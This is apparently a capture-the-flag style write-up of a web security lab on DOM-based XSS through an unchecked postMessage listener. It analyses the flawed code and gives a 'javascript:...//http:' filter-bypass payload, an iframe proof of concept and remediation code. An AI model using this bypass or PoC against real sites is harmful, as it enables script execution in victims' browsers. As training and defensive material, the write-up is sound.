Markdown

````
# DOM-based Open Redirection via Web Messaging

## 📌 Vulnerability Overview
* **Vulnerability Type:** DOM-based Open Redirection / DOM-based XSS
* **Vector:** HTML5 Web Messaging (`window.postMessage`)
* **Impact:** Arbitrary JavaScript execution (XSS) or redirecting users to malicious external sites.

---

## 🔍 Vulnerable Code Analysis

```javascript
window.addEventListener('message', function(e) {
    var url = e.data;
    if (url.indexOf('http:') > -1 || url.indexOf('https:') > -1) {
        location.href = url;
    }
});
````

### Breakdown & Flaws:

1. **Unvalidated Origin:** The `message` event listener does not check `e.origin`, allowing any domain to send messages via `postMessage`.
    
2. **Flawed URL Validation:** The code uses `indexOf('http:') > -1` to validate the URL. It only checks if the string `http:` or `https:` **exists anywhere** in the payload, rather than verifying if the URL actually starts with a valid scheme or domain.
    
3. **Unsafe Sink:** `location.href = url;` processes the input. If the input starts with `javascript:`, the browser executes the JS code instead of redirecting.
    

## 💡 Bypass & Payload Logic

To execute arbitrary JavaScript while satisfying the flawed validation:

- **Protocol:** Use `javascript:` scheme at the beginning of the string to trigger execution.
    
- **Filter Bypass:** Append `//http:` at the end. The `//` acts as a single-line comment in JavaScript, causing the JS interpreter to ignore `http:` while `indexOf('http:')` still returns a match.
    

### Payload:

Plaintext

```
javascript:print()//http:
```

## 🚀 Exploit PoC

Deploy the following HTML code on the attacker's server (Exploit Server):

HTML

```
<iframe src="[https://TARGET-LAB-ID.web-security-academy.net/](https://TARGET-LAB-ID.web-security-academy.net/)" 
        onload="this.contentWindow.postMessage('javascript:print()//http:', '*')">
</iframe>
```

## 🛡️ Remediation & Prevention

1. **Validate Origin:** Always verify `e.origin` before accepting messages.
    
    JavaScript
    
    ```
    if (e.origin !== "[https://trusted-domain.com](https://trusted-domain.com)") return;
    ```
    
2. **Strict URL Parsing:** Use the standard `URL` API to validate protocols and destinations instead of naive string matching (`indexOf`).
    
    JavaScript
    
    ```
    try {
        var parsed = new URL(e.data);
        if (parsed.protocol === 'http:' || parsed.protocol === 'https:') {
            location.href = parsed.href;
        }
    } catch(err) {
        // Invalid URL
    }
    ```